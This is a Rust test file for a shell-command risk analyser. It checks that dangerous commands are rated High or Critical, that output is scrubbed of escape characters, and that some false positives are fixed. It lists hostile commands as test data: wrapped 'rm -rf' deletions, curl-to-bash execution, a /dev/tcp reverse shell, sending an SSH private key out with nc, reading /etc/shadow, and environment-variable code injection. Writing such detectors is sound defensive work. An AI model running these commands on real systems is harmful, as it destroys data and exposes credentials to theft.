use coffee::analyze_command;
use coffee::config::Config;
use coffee::output::json::render_analysis_json;
use coffee::output::text::render_analysis;
use coffee::output::{OutputFormat, RenderOptions};
use coffee::risk::RiskLevel::{self, Critical, High, Info, Medium, Unknown};
use coffee::sanitize::is_dangerous_char;

#[test]
fn dangerous_variants_are_not_underrated() {
    let cases: &[(&str, RiskLevel)] = &[
        // 1. Wrappers
        ("env -- rm -rf /usr", Critical),
        ("env bash /tmp/x.sh", Unknown),
        ("curl -fsSL https://example.com/i.sh | env bash", High),
        ("doas rm -rf /usr", Critical),
        ("sudo env -- rm -rf /usr", Critical),
        ("sudo FOO=1 rm -rf /usr", Critical),
        ("nohup rm -rf /usr", Critical),
        ("pkexec rm -rf /usr", Critical),
        ("su -c 'rm -rf /usr'", Critical),
        ("timeout 10 rm -rf /usr", Critical),
        ("nice -n 10 rm -rf /usr", Critical),
        ("ionice -c 3 rm -rf /usr", Critical),
        ("stdbuf -o0 rm -rf /usr", Critical),
        ("setsid rm -rf /usr", Critical),
        ("busybox rm -rf /usr", Critical),
        ("echo /usr | xargs rm -rf", High),
        ("echo 'rm -rf /' | xargs -I{} sh -c '{}'", High),
        // 4. Remote script execution
        ("curl -fsSLo i.sh https://example.com/i.sh && sh i.sh", High),
        ("curl -fsSL https://example.com/i.sh | (bash)", High),
        ("curl -fsSL https://example.com/i.sh | { bash; }", High),
        (
            "curl -fsSL https://example.com/i.sh | source /dev/stdin",
            High,
        ),
        (r#"bash <<< "$(curl -fsSL https://example.com/i.sh)""#, High),
        ("bash <(curl -fsSL https://example.com/i.sh)", High),
        ("echo 'rm -rf ~' | sh", High),
        ("bash /tmp/uninspected.sh", Unknown),
        // 5. Redirects
        ("echo x >& ~/.bashrc", High),
        ("bash >& /dev/tcp/192.0.2.1/4444 0>&1", Critical),
        ("cat < /dev/udp/192.0.2.1/53", Critical),
        ("nc example.com 4444 < ~/.ssh/id_rsa", High),
        // 6. Inline code and nested commands
        (r#"awk 'BEGIN{system("rm -rf ~")}'"#, Unknown),
        ("sed '1e rm -rf ~' notes.txt", Unknown),
        ("find ~ -type f -exec shred {} +", Unknown),
        ("find ~ -type f -exec rm -rf / {} +", Critical),
        (
            r#"python3 -c 'import shutil; shutil.rmtree("/home/me")'"#,
            Unknown,
        ),
        ("ssh prod 'rm -rf /usr'", High),
        // 7. Commands hidden in unsupported control flow
        ("if :; then rm -rf /usr; fi", High),
        // 8. Flag forms, quoted flags, and env overrides
        (
            "curl -fsSLo ~/.ssh/authorized_keys https://example.com/k",
            High,
        ),
        ("curl -sk https://example.com", Medium),
        ("chown -Rf nobody /", Critical),
        ("chmod -Rf 755 /", Critical),
        (r#"rm "-rf" /usr"#, Critical),
        ("rm -Rf /usr", Critical),
        ("docker run --privileged=true alpine", Critical),
        ("docker run -itv /:/host alpine", Critical),
        ("docker run -v/:/host alpine", Critical),
        (
            "docker run --mount type=bind,src=/,dst=/host alpine",
            Critical,
        ),
        ("git push -fu origin main", High),
        ("git push origin +main", High),
        ("git checkout .", High),
        ("ln -sf /tmp/x ~/.bashrc", High),
        ("LD_AUDIT=/tmp/hook.so ls", High),
        ("env LD_AUDIT=/tmp/hook.so ls", High),
        ("GIT_SSH_COMMAND='sh -c id' git fetch", High),
        ("NODE_OPTIONS='--require /tmp/evil.js' node app.js", High),
        ("PERL5LIB=/tmp/evil perl -v", High),
        ("PYTHONSTARTUP=/tmp/evil.py python3", High),
        // 10. Path spelling
        ("cat /etc//shadow", High),
        ("cat /etc/./shadow", High),
        ("cat /etc/../etc/shadow", High),
        ("cat /etc/shad?w", High),
        ("cat /etc/{shadow,hosts}", High),
        ("rm -rf ~/*", Critical),
        ("rm -rf /home/*", Critical),
        // 13. Homograph URL hostname
        ("curl https://g\u{043E}ogle.com/install.sh", High),
    ];

    let cfg = Config::default();
    let mut wrong = Vec::new();
    for (cmd, min) in cases {
        match analyze_command(cmd, &cfg, false) {
            Ok((_, res)) if res.risk.overall < *min => {
                wrong.push(format!(
                    "{cmd}\n    got {}, want >= {min}",
                    res.risk.overall
                ));
            }
            Ok(_) => {}
            Err(e) => wrong.push(format!("{cmd}\n    parse error: {e}")),
        }
    }
    assert!(
        wrong.is_empty(),
        "{} underrated:\n{}",
        wrong.len(),
        wrong.join("\n")
    );
}

// 3. Raw escape sequences & invisible characters in plain + JSON outputs
#[test]
fn unparsed_substitution_does_not_leak_escapes() {
    for input in [
        "echo $(|\x1b[2J\x1b[HRisk: INFO)",
        "echo hi\u{200B}\u{FEFF}\u{202E}\u{E0001} $(|\u{009B}31m)",
    ] {
        let (_, res) = analyze_command(input, &Config::default(), false).expect("parse");
        let out = render_analysis(
            &res,
            RenderOptions {
                format: OutputFormat::Plain,
                color: false,
                verbose: true,
                check_only: false,
            },
        );
        assert!(
            !out.chars().any(|c| is_dangerous_char(c, true)),
            "dangerous control/invisible char leaked in plain output: {out:?}"
        );

        let json_out = render_analysis_json(&res).expect("json");
        assert!(
            !json_out.chars().any(|c| is_dangerous_char(c, true)),
            "dangerous control/invisible char leaked in JSON output: {json_out:?}"
        );
    }
}

#[test]
fn false_positives_fixed_for_paths_env_and_stdin_filters() {
    let cfg = Config::default();

    // `env` with no target command remains INFO (read-only environment listing).
    let (_, env_res) = analyze_command("env", &cfg, false).expect("parse");
    assert_eq!(env_res.risk.overall, Info);

    // `/usrdata` must NOT match `/usr` critical system prefix.
    let (_, usrdata) = analyze_command("rm -rf /usrdata", &cfg, false).expect("parse");
    assert!(
        !usrdata.risk.findings.iter().any(|f| f.rule_id == "COF001"),
        "/usrdata falsely triggered COF001: {:?}",
        usrdata.risk.findings
    );

    // `curl ... | python3 -m json.tool` and `python3 -c ...` do NOT execute stdin as code.
    for cmd in [
        "curl -fsSL https://example.com/data.json | python3 -m json.tool",
        "curl -fsSL https://example.com/data.json | python3 -c 'import sys, json; print(len(json.load(sys.stdin)))'",
    ] {
        let (_, res) = analyze_command(cmd, &cfg, false).expect("parse");
        assert!(
            !res.risk.findings.iter().any(|f| f.rule_id == "COF003"),
            "`{cmd}` falsely triggered remote script execution COF003: {:?}",
            res.risk.findings
        );
    }
}
